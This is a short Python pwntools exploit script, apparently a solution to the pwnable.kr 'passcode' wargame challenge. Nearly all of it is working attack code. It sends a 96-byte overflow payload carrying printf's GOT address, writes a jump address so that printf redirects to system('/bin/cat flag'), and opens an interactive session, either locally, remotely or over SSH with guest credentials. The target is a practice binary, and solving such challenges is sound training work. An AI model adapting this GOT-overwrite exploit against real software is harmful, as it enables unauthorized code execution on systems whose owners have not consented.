import argparse
import sys, os
sys.path.append(os.environ.get('PWNFAST_PATH'))
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
_p.add_argument('-s', action="store_true")
args = _p.parse_args()


PROG = './passcode'
host, port = 'pwnable.kr', 2222

def start():
    if args.r:
        return PwnRemote(PROG, host, port)
    elif args.s:
        return PwnSsh(PROG, 'passcode', host, port, 'guest')
    else:
        return PwnLocal(PROG, args.d)


### ------------------ EXPLOIT ------------------ ###

# Exploit: overwrite printf@got -> system('/bin/cat flag')
r = start()

pay = b'A' * 96
pay += p32(r.got['printf'])

r.sl(pay)

system_chain = 0x0804929e
r.sl(str(system_chain))

r.interactive()
